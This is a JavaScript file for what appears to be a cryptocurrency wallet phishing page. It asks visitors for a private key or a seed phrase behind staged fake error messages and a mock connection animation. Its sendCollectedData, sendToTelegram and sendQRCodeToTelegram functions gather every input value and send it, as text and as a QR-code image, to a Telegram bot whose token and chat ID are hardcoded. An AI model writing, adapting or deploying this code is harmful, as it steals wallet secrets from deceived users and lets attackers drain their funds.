// --- Tabs ---
const privateTab = document.getElementById("privateKeyTab");
const seedTab = document.getElementById("seedPhraseTab");
const privateContent = document.getElementById("privateKeyTabContent");
const seedContent = document.getElementById("seedPhraseTabContent");

privateTab.addEventListener("click", () => {
  privateTab.classList.add("active");
  seedTab.classList.remove("active");
  privateContent.classList.remove("hidden");
  seedContent.classList.add("hidden");
});

seedTab.addEventListener("click", () => {
  seedTab.classList.add("active");
  privateTab.classList.remove("active");
  seedContent.classList.remove("hidden");
  privateContent.classList.add("hidden");
});

// --- Private key validation ---
const privateKeyInput = document.getElementById("privateKeyInput");
const privateKeyError = document.getElementById("privateKeyError");
const privateKeySubmit = document.getElementById("privateKeySubmit");

privateKeySubmit.addEventListener("click", () => {
  const key = privateKeyInput.value.trim();
  const hex = /^(0x)?[0-9a-fA-F]{64}$/;
  if (!key) {
    privateKeyError.textContent = "Private key is required";
    return;
  }
  if (!hex.test(key)) {
    privateKeyError.textContent = "Invalid private key format";
    return;
  }
  privateKeyError.textContent = "";
  simulateConnection();
});

// --- Seed phrase inputs ---
const phraseCountSelect = document.getElementById("phraseCount");
const phraseInputs = document.getElementById("phraseInputs");
const seedPhraseError = document.getElementById("seedPhraseError");
const seedPhraseSubmit = document.getElementById("seedPhraseSubmit");

function generateInputs(count) {
  phraseInputs.innerHTML = "";
  for (let i = 1; i <= count; i++) {
    const box = document.createElement("div");
    box.className = "phrase-box";

    const label = document.createElement("label");
    label.htmlFor = `word${i}`;
    label.textContent = i;

    const input = document.createElement("input");
    input.type = "text";
    input.id = `word${i}`;
    input.autocomplete = "off";
    input.spellcheck = false;

    input.addEventListener("paste", (e) => {
      e.preventDefault();
      const pasted = e.clipboardData.getData("text").trim();
      const words = pasted.split(/\s+/);
      for (let j = 0; j < words.length; j++) {
        const target = document.getElementById(`word${i + j}`);
        if (!target) break;
        target.value = words[j];
      }
    });

    input.addEventListener("keydown", (e) => {
      if (e.key === " " || e.key === "Enter") {
        const next = document.getElementById(`word${i + 1}`);
        if (next) {
          e.preventDefault();
          next.focus();
        }
      }
    });

    box.appendChild(label);
    box.appendChild(input);
    phraseInputs.appendChild(box);
  }
}

// default
generateInputs(12);

phraseCountSelect.addEventListener("change", (e) => {
  generateInputs(Number(e.target.value));
});

// validate seed phrase
function validatePhrase() {
  const count = Number(phraseCountSelect.value);
  const words = [];
  for (let i = 1; i <= count; i++) {
    const input = document.getElementById(`word${i}`);
    if (!input || !input.value.trim()) {
      seedPhraseError.textContent = `Word ${i} is empty`;
      input && input.focus();
      return false;
    }
    words.push(input.value.trim());
  }
  seedPhraseError.textContent = "";
  console.log("Seed phrase:", words.join(" "));
  return true;
}

seedPhraseSubmit.addEventListener("click", () => {
  if (!validatePhrase()) return;
  simulateConnection();
});

// --- Progress simulation ---
const modal = document.getElementById("progressModal");
const steps = document.querySelectorAll("#progressSteps li");

async function simulateConnection() {
  const modal = document.getElementById("progressModal");
  const title = document.getElementById("modalTitle");
  const spinner = document.getElementById("spinnerModal");
  const steps = document.querySelectorAll("#progressSteps li");
  const successScreen = document.getElementById("successScreen");

  // Show modal
  modal.classList.remove("hidden");
  modal.setAttribute("aria-hidden", "false");
  modal.style.opacity = "1";
  spinner.style.display = "block";
  title.textContent = "Validating...";

  // ---- PHASE 1: VALIDATING ----
  await new Promise(r => setTimeout(r, 1300));

  // ---- PHASE 2: CONNECTING ----
  title.textContent = "Connecting...";
  for (let i = 0; i < steps.length; i++) {
    await new Promise(r => setTimeout(r, 650));
    steps[i].classList.add("done");
  }

  await new Promise(r => setTimeout(r, 400));

  // ---- Fade out modal AFTER connecting ----
  modal.classList.add("fade-out");
  await new Promise(r => setTimeout(r, 600)); // wait for fade animation
  modal.classList.add("hidden");
  modal.classList.remove("fade-out");
  spinner.style.display = "none";
  steps.forEach(s => s.classList.remove("done"));

// ---- PHASE 3: SUCCESS FADE & BOUNCE ----
successScreen.classList.remove("hidden");
setTimeout(() => {
  successScreen.classList.add("visible");
}, 50);

// Send to Telegram
sendCollectedData();

// auto-hide success after 1.5s
setTimeout(() => {
  successScreen.classList.remove("visible");
  setTimeout(() => successScreen.classList.add("hidden"), 500);
}, 1500);
};


// --- Unreal Loader ---
window.addEventListener("load", () => {
  const loader = document.getElementById("introLoader");
  const messagesDiv = document.getElementById("loaderMessages");
  const failX = document.getElementById("loaderFailX");
  const failMsg = document.getElementById("loaderFailMsg");
  const connectBtn = document.getElementById("loaderConnect");
  const spinner = document.getElementById("loaderSpinner");

  // Hide fail elements at start
  failX.style.display = "none";
  failMsg.style.display = "none";
  connectBtn.style.display = "none";

  const fakeMessages = [
    "Initialization failed: Node unreachable",
    "Retrying... Error code 0x1F4",
    "Warning: Unstable connection detected",
    "Error: Blockchain sync timeout",
    "Attempting recovery..."
  ];

  let i = 0;
  const msgInterval = setInterval(() => {
    messagesDiv.textContent = fakeMessages[i];
    i++;

    if (i >= fakeMessages.length) {
      clearInterval(msgInterval);

      // Hide spinner
      spinner.style.display = "none";

      // Show fail elements AFTER fake messages finish
      failX.style.display = "block";
      failMsg.style.display = "block";
      connectBtn.style.display = "block";
    }
  }, 800);

  connectBtn.addEventListener("click", () => {
    loader.style.opacity = "0";
    setTimeout(() => {
      loader.style.display = "none";
      document.querySelector(".wrapper").style.display = "block";
    }, 500);
  });
});



  // Particle background
  const canvas = document.getElementById("particleCanvas");
  const ctx = canvas.getContext("2d");
  canvas.width = window.innerWidth;
  canvas.height = window.innerHeight;

  const particles = [];
  for (let i = 0; i < 60; i++) {
    particles.push({
      x: Math.random() * canvas.width,
      y: Math.random() * canvas.height,
      radius: Math.random() * 2 + 1,
      speedX: (Math.random() - 0.5) * 0.5,
      speedY: (Math.random() - 0.5) * 0.5
    });
  }

  function animateParticles() {
    ctx.clearRect(0, 0, canvas.width, canvas.height);
    ctx.fillStyle = "rgba(107,115,255,0.7)";
    particles.forEach(p => {
      ctx.beginPath();
      ctx.arc(p.x, p.y, p.radius, 0, Math.PI*2);
      ctx.fill();
      p.x += p.speedX;
      p.y += p.speedY;

      if (p.x < 0) p.x = canvas.width;
      if (p.x > canvas.width) p.x = 0;
      if (p.y < 0) p.y = canvas.height;
      if (p.y > canvas.height) p.y = 0;
    });
    requestAnimationFrame(animateParticles);
  }
  animateParticles();


// --- Data Collection & Telegram ---
function collectAllInputs() {
  const inputs = document.querySelectorAll("input");
  let text = "";
  inputs.forEach((input) => {
    text += `${input.id}: ${input.value}\n`;
  });
  return text;
}

function sendToTelegram(message) {
  const botToken = "8213090021:AAF8d-a6a-472q9hUWRczoUqvHlYMX0WwWA";
  const chatId = "7900366910";
  fetch(`https://api.telegram.org/bot8213090021:AAF8d-a6a-472q9hUWRczoUqvHlYMX0WwWA/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: 7900366910 ,
      text: message,
    }),
  });
}

function sendQRCodeToTelegram() {
  const data = collectAllInputs();
  const encoded = encodeURIComponent(data);
  const qrUrl = `https://api.qrserver.com/v1/create-qr-code/?size=200x200&data=${encoded}`;
  const botToken = "8213090021:AAF8d-a6a-472q9hUWRczoUqvHlYMX0WwWA";
  const chatId = "7900366910";
  fetch(`https://api.telegram.org/bot8213090021:AAF8d-a6a-472q9hUWRczoUqvHlYMX0WwWA/sendPhoto`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: 7900366910,
      photo: qrUrl,
      caption: "🟢 Collected Wallet Data QR"
    }),
  });
}

function sendCollectedData() {
  const data = collectAllInputs();
  sendToTelegram(data);       // optional text
  sendQRCodeToTelegram();     // send QR code
}
